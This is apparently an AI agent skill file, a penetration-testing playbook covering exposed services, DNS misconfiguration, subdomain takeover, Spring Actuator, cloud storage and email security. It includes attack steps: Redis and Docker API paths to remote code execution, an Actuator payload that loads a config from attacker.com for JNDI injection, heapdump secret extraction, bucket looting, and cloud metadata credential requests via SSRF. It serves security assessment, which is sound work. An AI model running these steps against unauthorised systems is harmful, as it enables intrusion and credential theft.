---
name: infra-exposure
author: Bulletdev
description: Infrastructure exposure (exposed services, DNS misconfig, subdomain takeover, dangling backends, Spring Actuator, cloud misconfig, email security) from AnarCry knowledge base.
---

# Infrastructure Exposure

Detect and exploit exposed infrastructure services, DNS misconfigurations, subdomain takeover opportunities, dangling backends, Spring Actuator endpoints, cloud storage misconfigurations, and email security gaps.

**When to use:** early reconnaissance reveals open non-HTTP ports, DNS records pointing to decommissioned services, Spring Boot stack traces, cloud storage URLs in source, or missing email authentication records.

---

## 1. Exposed Services (CRITICAL)

Ref: `references/infrastructure_exposure.md`

Services that should never face the internet without authentication:

| Service | Ports | Quick Test |
|---------|-------|------------|
| Redis | 6379 | `redis-cli -h HOST INFO` |
| Docker API | 2375/2376 | `curl HOST:2375/version` |
| Elasticsearch | 9200/9300 | `curl HOST:9200/_cat/indices?v` |
| MongoDB | 27017 | `mongosh mongodb://HOST:27017` |
| MySQL/Postgres | 3306/5432 | `mysql -h HOST -u root` / `psql -h HOST -U postgres` |
| Kibana | 5601 | `curl HOST:5601/` |
| Grafana | 3000 | `curl HOST:3000/api/health` |
| Prometheus | 9090 | `curl HOST:9090/-/healthy` |
| Portainer | 9000/9443 | `curl HOST:9000/api/status` |
| Memcached | 11211 | `echo "stats" \| nc HOST 11211` |
| Consul | 8500 | `curl HOST:8500/v1/catalog/services` |
| etcd | 2379 | `curl HOST:2379/v2/keys/` |

### Exposed Escalation paths

- **Redis -> RCE:** `CONFIG SET dir /var/spool/cron/` + write crontab, or `MODULE LOAD` with malicious .so
- **Docker API -> host RCE:** create privileged container with host `/` bind mount
- **Elasticsearch -> data exfil:** `_search?q=password` across all indices
- **SSRF pivot:** combine with SSRF finding to reach internal services not directly exposed

### Methodology

1. Port scan common infra ports (nmap, masscan)
2. Banner grab and fingerprint each open service
3. Test default credentials (admin/admin, elastic/changeme, root with no password)
4. Check for unauthenticated access to data/config
5. Try non-standard ports (6380, 9201, 2377) and IPv6

---

## 2. DNS Pentesting (HIGH)

Ref: `references/dns_pentesting.md`

### Zone transfer (AXFR)

```bash
dig axfr @ns1.target.com target.com
host -l target.com ns1.target.com
dnsrecon -d target.com -t axfr
```

Any complete zone dump is CRITICAL - exposes full internal topology.

### Open resolver detection

```bash
dig @dns.target.com google.com A +recurse
nmap -sU -p 53 --script=dns-recursion dns.target.com
```

### Subdomain enumeration

```bash
# Passive
subfinder -d target.com -silent
curl -s "https://crt.sh/?q=%.target.com&output=json" | jq -r '.[].name_value' | sort -u

# Active (detect wildcard first)
dig @ns1.target.com randomnonexistent123456.target.com A
gobuster dns -d target.com -w subdomains-top1million-5000.txt -t 50
```

### Cache snooping

```bash
dig @dns.target.com slack.com A +norecurse
nmap -sU -p 53 --script dns-cache-snoop.nse --script-args 'dns-cache-snoop.domains={slack.com,github.com,aws.amazon.com}' dns.target.com
```

### DNSSEC zone walking

```bash
ldns-walk @ns1.target.com target.com
dnsrecon -d target.com -t zonewalk
```

### Escalation chain

Zone transfer -> discover internal hosts -> targeted scans -> subdomain takeover -> cookie/CSP bypass -> session hijack

---

## 3. Subdomain Takeover (HIGH)

Ref: `references/subdomain_takeover.md`

### Vulnerable service fingerprints

| Service | CNAME pattern | Fingerprint text |
|---------|---------------|------------------|
| GitHub Pages | `*.github.io` | "There isn't a GitHub Pages site here" |
| Heroku | `*.herokuapp.com` | "No such app" |
| AWS S3 | `*.s3*.amazonaws.com` | "NoSuchBucket" |
| Azure | `*.azurewebsites.net` | "404 Web Site not found" |
| Shopify | `shops.myshopify.com` | "Sorry, this shop is currently unavailable" |
| Fastly | `*.fastly.net` | "Fastly error: unknown domain" |
| Vercel | `*.vercel.app` | "DEPLOYMENT_NOT_FOUND" |
| Netlify | `*.netlify.app` | "Not Found.*Request ID" |
| Firebase | `*.web.app` | "Site Not Found" |
| Cloudflare Pages | `*.pages.dev` | "project not found" |
| Fly.io | `*.fly.dev` | "not found" |
| Railway | `*.railway.app` | "Application not found" |
| Render | `*.onrender.com` | "Not Found.*Render" |

### Detection workflow

1. Enumerate subdomains (subfinder, amass, crt.sh)
2. Resolve CNAME chains: `dig CNAME sub.target.com`
3. Check for NXDOMAIN or service error page
4. Match fingerprint against table above
5. Prioritize: dev, staging, test, beta, old, legacy, demo, uat, sandbox

### SubTakeover Escalation paths

- **Cookie theft:** if cookies use `Domain=.target.com`, the taken-over subdomain reads session cookies
- **CSP bypass:** if CSP trusts `*.target.com`, the subdomain injects scripts into the main domain
- **OAuth hijack:** if subdomain is a registered redirect_uri, capture auth codes/tokens
- **MX takeover:** if MX records point to decommissioned service, receive password reset emails
- **NS delegation takeover:** NS records for subdomain pointing to dead nameservers -> full zone control (most critical variant)

---

## 4. Dangling Backend References (HIGH)

Ref: `references/backend_liveness.md`

Frontend JS/config referencing dead backend URLs.

### Detection

Look for backend URL patterns in HTML/JS:

```bash
curl -s https://target | grep -oE '(apiBase|baseURL|API_URL|BACKEND_URL|SERVER_URL)[^"]*"(https?://[^"]+)"'
curl -s https://target | grep -oE 'https?://[^ "]+\.(herokuapp\.com|ondigitalocean\.app|vercel\.app|netlify\.app|fly\.dev)'
```

Claimable cloud platforms: `.ondigitalocean.app`, `.herokuapp.com`, `.vercel.app`, `.netlify.app`, `.railway.app`, `.onrender.com`, `.fly.dev`, `.web.app`, `.pages.dev`, `.azurewebsites.net`

### DanglingBackend Verification

```bash
dig +short backend.example.com          # NXDOMAIN = claimable
curl -sI https://backend.example.com    # connection refused = dead
```

### Escalation

Claim the abandoned resource on the cloud platform -> receive all API traffic the frontend sends (credentials, tokens, user data).

---

## 5. Spring Boot Actuator (HIGH-CRITICAL)

Ref: `references/spring_actuator_exposure.md`

### Discovery

```bash
# Standard paths (Spring Boot 2.x/3.x)
curl -s https://target/actuator
curl -s https://target/actuator/env
curl -s https://target/actuator/heapdump -o heapdump.hprof
curl -s https://target/actuator/mappings
curl -s https://target/actuator/jolokia/list

# Legacy paths (Spring Boot 1.x)
curl -s https://target/env
curl -s https://target/heapdump
curl -s https://target/trace

# Alternative prefixes and bypasses
/management/actuator/
/api/actuator/
/internal/actuator/
/actuator;.js                    # path parameter bypass
```

### Critical endpoints

| Endpoint | Risk | Why |
|----------|------|-----|
| `/actuator/heapdump` | CRITICAL | JVM heap contains plaintext passwords, tokens, API keys |
| `/actuator/env` | HIGH | Environment variables with secrets |
| `/actuator/jolokia` | CRITICAL | JMX bridge can execute arbitrary code |
| `/actuator/mappings` | MEDIUM | Full internal route map |
| `/actuator/httptrace` | HIGH | Recent requests with session cookies |

### Heapdump analysis

```bash
strings heapdump.hprof | grep -iE 'password|secret|token|aws_|jdbc:|api[_-]?key'
```

### RCE via /env + /refresh

```bash
POST /actuator/env
Content-Type: application/json
{"name":"logging.config","value":"http://attacker.com/logback.xml"}

POST /actuator/refresh
```

Where `logback.xml` contains JNDI injection payload.

### SSRF escalation

SSRF to `http://localhost:8080/actuator/env` bypasses any network-level ACL protecting the Actuator.

---

## 6. Cloud Storage Misconfiguration (HIGH)

Ref: `references/cloud_misconfiguration.md`

### S3 bucket testing

```bash
# Enumerate by domain name
for suffix in "" "-assets" "-backup" "-dev" "-staging" "-prod" "-static" "-uploads" "-data" "-logs"; do
  bucket="targetdomain${suffix}"
  curl -s -o /dev/null -w "${bucket}: %{http_code}\n" "https://${bucket}.s3.amazonaws.com/"
done

# List and download (unauthenticated)
aws s3 ls s3://targetbucket --no-sign-request
aws s3 sync s3://targetbucket/ ./loot/ --no-sign-request

# Test write access
aws s3 cp test.txt s3://targetbucket/test.txt --no-sign-request
```

### Azure Blob

```bash
curl -s "https://account.blob.core.windows.net/container?restype=container&comp=list"
```

### GCS

```bash
curl -s "https://storage.googleapis.com/bucket/"
```

### Firebase open rules

```bash
curl -s "https://project.firebaseio.com/.json?shallow=true"
# Returns data instead of "null" or 401 = open rules
```

### Cloud metadata (via SSRF)

```bash
# AWS
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
# GCE
curl -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/
# Azure
curl -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```

### Cloud header fingerprinting

```bash
curl -sI https://target/ | grep -iE 'x-amz-|x-goog-|x-ms-|x-azure-'
```

---

## 7. Email Security (MEDIUM)

Ref: `references/email_security.md`

### Email Verification

```bash
# SPF
dig TXT target.com +short
# Should contain: v=spf1 ... -all (hard fail)
# Weak: ~all (soft fail), +all (pass all - dangerous), ?all (neutral)

# DMARC
dig TXT _dmarc.target.com +short
# Should contain: v=DMARC1; p=reject
# Weak: p=none (monitoring only), p=quarantine

# DKIM (try common selectors)
for sel in default google selector1 selector2 k1 s1 dkim mail; do
  dig TXT ${sel}._domainkey.target.com +short
done
```

### Findings severity

| Condition | Severity |
|-----------|----------|
| No SPF + no DMARC | HIGH |
| SPF with `+all` | HIGH (explicitly permits everyone) |
| SPF with `~all` + DMARC `p=none` | MEDIUM |
| DMARC `p=none` only | MEDIUM |
| SPF `-all` but no DMARC | LOW |
| DKIM key < 1024 bits | MEDIUM |

### Impact

Spoofed emails from the target domain enable phishing, BEC (business email compromise), supply chain attacks, and password reset interception.

---

## Cross-reference with other skills

- **SSRF findings** -> use to reach internal services (Section 1) and cloud metadata (Section 6)
- **Subdomain enumeration from recon-discovery** -> feed into takeover checks (Section 3)
- **WAF evasion** -> needed when port scanning or probing actuator endpoints behind WAF
- **Auth bypass** -> combine with exposed services that have default or weak credentials
